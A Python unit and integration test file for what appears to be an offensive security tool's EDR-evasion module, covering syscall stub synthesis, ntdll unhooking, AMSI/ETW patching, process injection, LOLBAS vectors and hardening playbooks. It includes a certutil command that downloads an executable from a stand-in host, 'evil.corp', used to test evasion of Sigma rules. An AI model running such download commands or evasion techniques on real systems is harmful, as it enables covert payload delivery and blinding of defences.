"""
Comprehensive Unit & Integration Test Suite for SpecterEvasion:
EDR/AV Defense Evasion, Direct/Indirect Syscalls, In-Memory Unhooking,
AMSI/ETW Blinding, Process Injection, LOLBAS Matrix, Sigma Obfuscation, and Telemetry.
"""

from __future__ import annotations

from fastapi.testclient import TestClient
from typer.testing import CliRunner

from netspecter.cli.main import app as cli_app
from netspecter.core.models import NetSpecterReport
from netspecter.dashboard.app import create_app
from netspecter.evasion.amsi_etw import AmsiEtwSynthesizer
from netspecter.evasion.engine import SpecterEvasionEngine
from netspecter.evasion.injection import InjectionEngine
from netspecter.evasion.lolbas_matrix import LolbasEngine
from netspecter.evasion.models import (
    EdrVendor,
    HookingType,
    LolbasCategory,
    SyscallArchitecture,
    SyscallMethod,
    UnhookingTechnique,
)
from netspecter.evasion.remediation_synthesizer import EvasionRemediationSynthesizer
from netspecter.evasion.sigma_mutator import SigmaMutatorEngine
from netspecter.evasion.soc_telemetry import EdrTelemetryEvaluator
from netspecter.evasion.syscalls import SyscallEngine
from netspecter.evasion.unhooking import UnhookingEngine

runner = CliRunner()


# ==============================================================================
# 1. Syscall Engine & Hook Detection Tests
# ==============================================================================


def test_syscall_engine_hells_gate_clean_stub():
    engine = SyscallEngine()
    # Preamble: mov r10, rcx (4c 8b d1); mov eax, 0x0018 (b8 18 00 00 00)
    clean_bytes = b"\x4c\x8b\xd1\xb8\x18\x00\x00\x00\x0f\x05\xc3"
    ssn, method, hook_type = engine.resolve_ssn_hells_gate("NtAllocateVirtualMemory", clean_bytes)

    assert ssn == 0x0018
    assert method == SyscallMethod.HELLS_GATE
    assert hook_type == HookingType.CLEAN


def test_syscall_engine_halos_gate_hooked_stub():
    engine = SyscallEngine()
    # E9 JMP Hook installed by EDR sensor
    hooked_bytes = b"\xe9\xaa\xbb\xcc\xdd\x90\x90\x90"
    ssn, method, hook_type = engine.resolve_ssn_hells_gate("NtAllocateVirtualMemory", hooked_bytes)

    assert ssn == 0x0018
    assert method == SyscallMethod.HALOS_GATE
    assert hook_type == HookingType.JMP_INSTRUCTION


def test_direct_and_indirect_syscall_stubs():
    engine = SyscallEngine()

    # Direct Syscall
    direct_stub, _ = engine.synthesize_stub(
        "NtWriteVirtualMemory", method=SyscallMethod.DIRECT_SYSCALL
    )
    assert direct_stub.architecture == SyscallArchitecture.X86_64
    assert "syscall" in direct_stub.assembly_code
    assert direct_stub.indirect_syscall_address is None

    # Indirect Syscall
    indirect_stub, _ = engine.synthesize_stub(
        "NtCreateThreadEx",
        method=SyscallMethod.INDIRECT_SYSCALL,
        gadget_address="ntdll!0x7FFF12345678",
    )
    assert "jmp r11" in indirect_stub.assembly_code
    assert indirect_stub.indirect_syscall_address == "ntdll!0x7FFF12345678"
    assert indirect_stub.evades_userland_hooks is True


# ==============================================================================
# 2. Unhooking Engine Tests
# ==============================================================================


def test_unhooking_plans_generation():
    engine = UnhookingEngine()
    plans = engine.generate_all_plans()

    assert len(plans) == 3
    techniques = [p.technique for p in plans]
    assert UnhookingTechnique.DISK_OVERWRITE in techniques
    assert UnhookingTechnique.KNOWN_DLLS_SECTION in techniques
    assert UnhookingTechnique.PERUNS_FART in techniques

    disk_plan = next(p for p in plans if p.technique == UnhookingTechnique.DISK_OVERWRITE)
    assert disk_plan.requires_disk_access is True
    assert "VirtualProtect" in disk_plan.c_source_recipe

    known_dlls_plan = next(p for p in plans if p.technique == UnhookingTechnique.KNOWN_DLLS_SECTION)
    assert known_dlls_plan.requires_disk_access is False
    assert "\\\\KnownDlls\\\\ntdll.dll" in known_dlls_plan.c_source_recipe


# ==============================================================================
# 3. AMSI & ETW Blinding Tests
# ==============================================================================


def test_amsi_etw_recipes():
    synthesizer = AmsiEtwSynthesizer()
    recipes = synthesizer.generate_all_recipes()

    assert len(recipes) == 3
    subsystems = [r.target_subsystem for r in recipes]
    assert "AMSI" in subsystems
    assert "ETW" in subsystems

    hw_bp = next(r for r in recipes if "hardware" in r.technique.value)
    assert hw_bp.detection_avoidance_score >= 95.0
    assert "Dr0" in hw_bp.c_harness_code

    etw_patch = next(r for r in recipes if r.target_subsystem == "ETW")
    assert etw_patch.patch_bytes_hex == "31c0c3"
    assert "EtwEventWrite" in etw_patch.target_function


# ==============================================================================
# 4. Process Injection Tests
# ==============================================================================


def test_injection_recipes():
    engine = InjectionEngine()
    recipes = engine.generate_all_recipes()

    assert len(recipes) == 3
    early_bird = next(r for r in recipes if "early_bird" in r.technique.value)
    assert early_bird.bypasses_sysmon_id8 is True
    assert "QueueUserAPC" in early_bird.thread_execution_api

    module_stomping = next(r for r in recipes if "module_stomping" in r.technique.value)
    assert "LoadLibraryExA" in module_stomping.memory_allocation_api


# ==============================================================================
# 5. LOLBAS Matrix Tests
# ==============================================================================


def test_lolbas_matrix_queries():
    engine = LolbasEngine()
    vectors = engine.get_all_vectors(
        payload_url="http://10.0.0.1/p.dll", output_file="C:\\Temp\\p.dll"
    )

    assert len(vectors) >= 10
    names = [v.binary_name for v in vectors]
    assert "certutil.exe" in names
    assert "mshta.exe" in names
    assert "regsvr32.exe" in names

    applocker_bypasses = engine.get_applocker_bypasses()
    assert len(applocker_bypasses) >= 5

    downloads = engine.filter_by_category(LolbasCategory.DOWNLOAD)
    assert any(v.binary_name == "certutil.exe" for v in downloads)


# ==============================================================================
# 6. Sigma Obfuscation Mutation Tests
# ==============================================================================


def test_sigma_mutations():
    engine = SigmaMutatorEngine()
    evals = engine.test_evasion_suite(
        "certutil.exe -urlcache -split -f http://evil.corp/a.exe a.exe"
    )

    assert len(evals) >= 4
    assert any(e.evades_rule for e in evals)
    techniques = [e.mutation_technique for e in evals]
    assert "caret_insertion" in techniques
    assert "env_var_slicing" in techniques


# ==============================================================================
# 7. EDR Telemetry Evaluator Tests
# ==============================================================================


def test_edr_telemetry_evaluator():
    evaluator = EdrTelemetryEvaluator()
    evals = evaluator.evaluate_all(
        uses_indirect_syscalls=True,
        uses_unhooking=True,
        uses_amsi_bypass=True,
        uses_early_bird_apc=True,
    )

    assert len(evals) == 4
    vendors = [e.vendor for e in evals]
    assert EdrVendor.MICROSOFT_DEFENDER_FOR_ENDPOINT in vendors
    assert EdrVendor.CROWDSTRIKE_FALCON in vendors
    assert EdrVendor.SENTINELONE_SINGULARITY in vendors

    for e in evals:
        assert 0.0 <= e.overall_evasion_probability <= 100.0
        assert len(e.blind_spots) > 0
        assert len(e.hardening_recommendations) > 0


# ==============================================================================
# 8. Hardening Synthesizer Tests
# ==============================================================================


def test_remediation_synthesizer():
    synthesizer = EvasionRemediationSynthesizer()
    playbooks = synthesizer.generate_all_playbooks()

    assert "asr_hardening_script.ps1" in playbooks
    assert "sysmon_detection_config.xml" in playbooks
    assert "wdac_lolbas_block_policy.xml" in playbooks

    assert "Set-MpPreference" in playbooks["asr_hardening_script.ps1"]
    assert "ProcessCreate" in playbooks["sysmon_detection_config.xml"]
    assert "certutil.exe" in playbooks["sysmon_detection_config.xml"]


# ==============================================================================
# 9. Full Engine Assessment & NetSpecter Integration Tests
# ==============================================================================


def test_specter_evasion_engine_full_run():
    engine = SpecterEvasionEngine(
        target_hostname="WORKSTATION-CORP",
        active_edr=EdrVendor.MICROSOFT_DEFENDER_FOR_ENDPOINT,
    )
    report = engine.run_full_assessment(simulate_hooks=True, test_lolbas_count=10)

    assert report.target_hostname == "WORKSTATION-CORP"
    assert report.active_edr == EdrVendor.MICROSOFT_DEFENDER_FOR_ENDPOINT
    assert report.overall_evasion_score > 0.0
    assert len(report.detected_hooks) > 0
    assert len(report.synthesized_syscalls) > 0
    assert len(report.core_findings) > 0

    # Integration with core NetSpecterReport
    ns_report = NetSpecterReport(
        target="192.168.1.100",
        evasion_report=report,
    )
    ns_report.calculate_summary()

    assert ns_report.summary.critical_findings > 0 or ns_report.summary.high_findings > 0
    titles = [f.title for f in ns_report.all_findings]
    assert any("DEFENSE EVASION" in t for t in titles)


# ==============================================================================
# 10. CLI Command Tests
# ==============================================================================


def test_evasion_cli_commands():
    # Assess command
    res_assess = runner.invoke(cli_app, ["evasion", "assess", "--host", "TEST-BOX", "--edr", "mde"])
    assert res_assess.exit_code == 0
    assert "SpecterEvasion Scorecard" in res_assess.stdout

    # Syscalls command
    res_sys = runner.invoke(cli_app, ["evasion", "syscalls", "--api", "NtAllocateVirtualMemory"])
    assert res_sys.exit_code == 0
    assert "Resolved SSN" in res_sys.stdout

    # Unhook command
    res_unhook = runner.invoke(cli_app, ["evasion", "unhook", "--technique", "knowndlls"])
    assert res_unhook.exit_code == 0
    assert "UnhookViaKnownDlls" in res_unhook.stdout

    # LOLBAS command
    res_lol = runner.invoke(cli_app, ["evasion", "lolbas", "--category", "download"])
    assert res_lol.exit_code == 0
    assert "certutil.exe" in res_lol.stdout


# ==============================================================================
# 11. Dashboard REST API Route Tests
# ==============================================================================


def test_evasion_dashboard_api_endpoints():
    app = create_app()
    client = TestClient(app)

    # 1. Status
    res_status = client.get("/api/evasion/status")
    assert res_status.status_code == 200
    assert res_status.json()["status"] == "operational"

    # 2. Assess
    res_assess = client.post(
        "/api/evasion/assess", json={"hostname": "API-TEST-HOST", "edr_vendor": "crowdstrike"}
    )
    assert res_assess.status_code == 200
    data = res_assess.json()
    assert data["target_hostname"] == "API-TEST-HOST"
    assert data["active_edr"] == EdrVendor.CROWDSTRIKE_FALCON.value

    # 3. Syscalls
    res_sys = client.get("/api/evasion/syscalls")
    assert res_sys.status_code == 200
    assert len(res_sys.json()) > 0

    # 4. EDR Matrix
    res_matrix = client.get("/api/evasion/edr-matrix")
    assert res_matrix.status_code == 200
    assert len(res_matrix.json()) == 4

    # 5. Hardening
    res_hard = client.get("/api/evasion/hardening")
    assert res_hard.status_code == 200
    assert "asr_hardening_script.ps1" in res_hard.json()
